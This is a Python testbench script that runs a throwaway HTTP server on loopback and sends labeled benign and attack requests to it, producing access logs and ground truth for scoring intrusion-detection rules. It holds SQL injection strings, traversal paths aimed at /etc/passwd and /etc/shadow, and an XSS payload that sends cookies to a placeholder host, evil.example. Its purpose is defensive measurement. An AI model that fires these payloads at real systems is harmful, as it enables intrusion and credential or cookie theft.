#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
"""
http_lab.py - generates REAL, labeled HTTP traffic (replaces
generate_logs.sh's hand-written nginx-style log lines with lines a real
local HTTP server actually wrote in response to real HTTP requests).

A disposable real HTTP server listens on 127.0.0.1:<port>, serves a
handful of real resources (actual 200 responses with actual bytes) and
a real 404 for anything else, and logs every real request in nginx's
combined-log format, which parsers/s01-parse/nginx-access.yaml already
parses. Real client threads then actually send:

  - benign:         ordinary GETs to real existing paths, a normal UA.
  - sql_injection:   a real GET whose query string carries one of
                     rules.yaml's own HTTP_SQLI patterns
                     ("union.*select", "' or 1=1").
  - path_traversal:  a real GET whose raw path carries "../" / "%2e%2e"
                     (rules.yaml's HTTP_TRAVERSAL patterns). The raw,
                     undecoded request-line path is what gets logged -
                     exactly what a real reverse proxy/access log does.
  - xss_attack:      a real GET with a <script> payload in the query
                     string. NOT covered by any rule in rules.yaml today -
                     this category is an honest, expected 0%-recall
                     finding, not a bug (same spirit as the
                     credential-stuffing and DNS gaps already documented
                     in testbench/README.md).
  - http_flood:      many rapid real GETs from one source IP. rules.yaml
                     has no HTTP-request-rate rule (only bouncer-xdp's
                     kernel-level packet-rate limiter, which these
                     already-established, real but modestly-paced HTTP
                     requests may not cross) - also flagged as a
                     plausible 0%/low-recall finding, reported honestly
                     either way.
  - web recon:       a real GET using one of rules.yaml's own
                     HTTP_SCANNER user-agent strings (sqlmap/nikto/...).

Every client binds its real source address to a real loopback alias, so
the server's recorded peer IP is a real observed socket peer, like
ssh_lab.py.

Usage:
  sudo python3 http_lab.py --out-dir OUT --port 8080 \
      --benign N --sqli N --traversal N --xss N --flood N --scanner N
"""
import argparse
import http.client
import os
import socket
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer
from socketserver import ThreadingMixIn
from urllib.parse import urlparse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from flowschema import FlowWriter, RollingWindow, new_row

KNOWN_PATHS = {
    "/": b"<html><body>Welcome</body></html>",
    "/products": b"<html><body>Product catalog</body></html>",
    "/static/app.css": b"body { font-family: sans-serif; }",
    "/login": b"<html><body>Login form</body></html>",
}

SCANNER_UAS = ["sqlmap/1.7.2#stable", "Nikto/2.5.0", "Mozilla/5.0 (gobuster/3.6)",
               "Wappalyzer", "masscan/1.3", "WPScan v3.8"]
BENIGN_UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
              "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15) Safari/605.1.15"]


class AccessLogHTTPRequestHandler(BaseHTTPRequestHandler):
    log_lock = threading.Lock()
    log_fh = None

    def do_GET(self):
        raw_path = self.path  # undecoded, exactly as sent on the wire
        parsed = urlparse(raw_path)
        body = KNOWN_PATHS.get(parsed.path)
        if body is None:
            status = 404
            body = b"Not Found"
        else:
            status = 200
        self.send_response(status)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
        self._write_access_log(raw_path, status, len(body))

    def _write_access_log(self, raw_path, status, nbytes):
        ts = time.strftime("%d/%b/%Y:%H:%M:%S +0000", time.gmtime())
        ua = self.headers.get("User-Agent", "-")
        line = (f'{self.client_address[0]} - - [{ts}] '
                f'"{self.command} {raw_path} HTTP/1.1" {status} {nbytes} "-" "{ua}"\n')
        with self.log_lock:
            self.log_fh.write(line)
            self.log_fh.flush()

    def log_message(self, fmt, *args):
        pass  # silence BaseHTTPRequestHandler's own stderr logging


class ThreadingHTTPServer(ThreadingMixIn, HTTPServer):
    daemon_threads = True


class CountingSocket(socket.socket):
    def __init__(self, *a, **kw):
        super().__init__(*a, **kw)
        self.bytes_sent = 0
        self.bytes_recv = 0
        self.sends = 0
        self.recvs = 0

    def sendall(self, data, *a, **kw):
        self.bytes_sent += len(data)
        self.sends += 1
        return super().sendall(data, *a, **kw)

    def recv(self, bufsize, *a, **kw):
        data = super().recv(bufsize, *a, **kw)
        self.bytes_recv += len(data)
        self.recvs += 1
        return data


class CountingHTTPConnection(http.client.HTTPConnection):
    def __init__(self, host, port, src_ip):
        super().__init__(host, port, timeout=5)
        self._src_ip = src_ip
        self.bytes_sent = 0
        self.bytes_recv = 0
        self.sends = 0
        self.recvs = 0

    def connect(self):
        self.sock = CountingSocket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.bind((self._src_ip, 0))
        self.sock.connect((self.host, self.port))


def ensure_alias(ip):
    if ip == "127.0.0.1":
        return
    subprocess.run(["ip", "addr", "add", f"{ip}/8", "dev", "lo"],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def remove_alias(ip):
    if ip == "127.0.0.1":
        return
    subprocess.run(["ip", "addr", "del", f"{ip}/8", "dev", "lo"],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def do_request(src_ip, port, path_with_query, ua, writer, rolling, label):
    t0 = time.time()
    conn = CountingHTTPConnection("127.0.0.1", port, src_ip)
    src_port = None
    status = 0
    nbytes = 0
    csock = None
    try:
        conn.connect()
        csock = conn.sock
        src_port = csock.getsockname()[1]
        conn.putrequest("GET", path_with_query, skip_host=True, skip_accept_encoding=True)
        conn.putheader("User-Agent", ua)
        conn.putheader("Connection", "close")
        conn.endheaders()
        resp = conn.getresponse()
        status = resp.status
        body = resp.read()
        nbytes = len(body)
    finally:
        try:
            conn.close()
        except Exception:
            pass

    duration_ms = (time.time() - t0) * 1000.0
    dst_ports, dst_ips, reqs_per_sec, inter_arrival_ms = rolling.record_and_compute(
        src_ip, t0, "127.0.0.1", port)

    bytes_in, bytes_out = csock.bytes_recv, csock.bytes_sent
    packets_in, packets_out = csock.recvs, csock.sends
    total_pkts = max(packets_in + packets_out, 1)
    pps = total_pkts / (duration_ms / 1000.0) if duration_ms > 0 else 0
    bps = (bytes_in + bytes_out) / (duration_ms / 1000.0) if duration_ms > 0 else 0

    parsed = urlparse(path_with_query)
    row = new_row(
        label,
        timestamp=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(t0)),
        flow_id=writer.next_flow_id(),
        src_ip=src_ip, src_port=src_port or "-",
        dst_ip="127.0.0.1", dst_port=port,
        protocol="TCP",
        duration_ms=round(duration_ms, 2),
        bytes_in=bytes_in, bytes_out=bytes_out,
        packets_in=packets_in, packets_out=packets_out,
        avg_packet_size=round((bytes_in + bytes_out) / total_pkts, 2),
        conn_state="CLOSED",
        packets_per_sec=round(pps, 3),
        bytes_per_sec=round(bps, 3),
        requests_per_sec=round(reqs_per_sec, 3),
        unique_dst_ports_10s=dst_ports,
        unique_dst_ips_10s=dst_ips,
        in_to_out_byte_ratio=round(bytes_in / max(bytes_out, 1), 3),
        inter_arrival_time_ms=(round(inter_arrival_ms, 2)
                                if inter_arrival_ms is not None else "-"),
        service="http",
        http_method="GET",
        uri_path=parsed.path,
        query_string=parsed.query if parsed.query else "-",
        user_agent=ua,
        http_status=status,
        payload_length=len(path_with_query),
        special_char_count=sum(path_with_query.count(c) for c in "'\"<>;=%."),
    )
    writer.write(row)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out-dir", required=True)
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--benign", type=int, default=300)
    ap.add_argument("--sqli", type=int, default=150)
    ap.add_argument("--traversal", type=int, default=150)
    ap.add_argument("--xss", type=int, default=150)
    ap.add_argument("--flood", type=int, default=150)
    ap.add_argument("--scanner", type=int, default=150)
    args = ap.parse_args()

    os.makedirs(args.out_dir, exist_ok=True)
    log_path = os.path.join(args.out_dir, "http_access.log")
    csv_path = os.path.join(args.out_dir, "http_ground_truth.csv")

    log_fh = open(log_path, "w")
    AccessLogHTTPRequestHandler.log_fh = log_fh

    server = ThreadingHTTPServer(("127.0.0.1", args.port), AccessLogHTTPRequestHandler)
    server_thread = threading.Thread(target=server.serve_forever, daemon=True)
    server_thread.start()

    writer = FlowWriter(csv_path, "http")
    rolling = RollingWindow()

    import random
    rng = random.Random(5678)

    print(f"[http_lab] server up on 127.0.0.1:{args.port}, logging to {log_path}")

    # --- benign ---
    for i in range(args.benign):
        path = rng.choice(list(KNOWN_PATHS.keys()))
        do_request("127.0.0.1", args.port, path, rng.choice(BENIGN_UAS),
                    writer, rolling, "benign")
        time.sleep(rng.uniform(0.005, 0.03))
    print(f"[http_lab] benign: {args.benign} real requests done")

    # --- sql_injection ---
    sqli_ip = "127.0.2.1"
    ensure_alias(sqli_ip)
    payloads = ["id=1%20union%20select%20username,password%20from%20users",
                "id=1'%20or%201=1--", "id=1%20UNION%20SELECT%20null,null--"]
    for i in range(args.sqli):
        p = "/products?" + rng.choice(payloads)
        do_request(sqli_ip, args.port, p, "curl/8.0", writer, rolling, "sql_injection")
        time.sleep(rng.uniform(0.01, 0.05))
    print(f"[http_lab] sql_injection: {args.sqli} real requests from {sqli_ip}")

    # --- path_traversal ---
    trav_ip = "127.0.2.2"
    ensure_alias(trav_ip)
    trav_paths = ["/../../../../etc/passwd", "/%2e%2e/%2e%2e/etc/shadow",
                  "/static/../../etc/passwd"]
    for i in range(args.traversal):
        p = rng.choice(trav_paths)
        do_request(trav_ip, args.port, p, "curl/8.0", writer, rolling, "path_traversal")
        time.sleep(rng.uniform(0.01, 0.05))
    print(f"[http_lab] path_traversal: {args.traversal} real requests from {trav_ip}")

    # --- xss_attack (documented gap: no rule covers this) ---
    xss_ip = "127.0.2.3"
    ensure_alias(xss_ip)
    xss_payloads = ["q=%3Cscript%3Ealert(1)%3C/script%3E",
                    "comment=%3Cscript%3Edocument.location='http://evil.example/'%2Bdocument.cookie%3C/script%3E"]
    for i in range(args.xss):
        p = "/products?" + rng.choice(xss_payloads)
        do_request(xss_ip, args.port, p, "Mozilla/5.0", writer, rolling, "xss_attack")
        time.sleep(rng.uniform(0.01, 0.05))
    print(f"[http_lab] xss_attack: {args.xss} real requests from {xss_ip} "
          f"(expected 0% detection - no rule covers XSS today)")

    # --- http_flood ---
    flood_ip = "127.0.2.4"
    ensure_alias(flood_ip)
    for i in range(args.flood):
        do_request(flood_ip, args.port, "/", "Mozilla/5.0", writer, rolling, "http_flood")
        time.sleep(rng.uniform(0.001, 0.005))
    print(f"[http_lab] http_flood: {args.flood} rapid real requests from {flood_ip}")

    # --- web recon / scanner ---
    scan_ip = "127.0.2.5"
    ensure_alias(scan_ip)
    for i in range(args.scanner):
        path = rng.choice(["/", "/admin", "/wp-login.php", "/.git/config"])
        do_request(scan_ip, args.port, path, rng.choice(SCANNER_UAS),
                    writer, rolling, "web_recon")
        time.sleep(rng.uniform(0.01, 0.05))
    print(f"[http_lab] web_recon: {args.scanner} real requests from {scan_ip}")

    writer.close()
    log_fh.close()
    for ip in (sqli_ip, trav_ip, xss_ip, flood_ip, scan_ip):
        remove_alias(ip)
    server.shutdown()
    print(f"[http_lab] done. log={log_path} ground_truth={csv_path}")


if __name__ == "__main__":
    main()
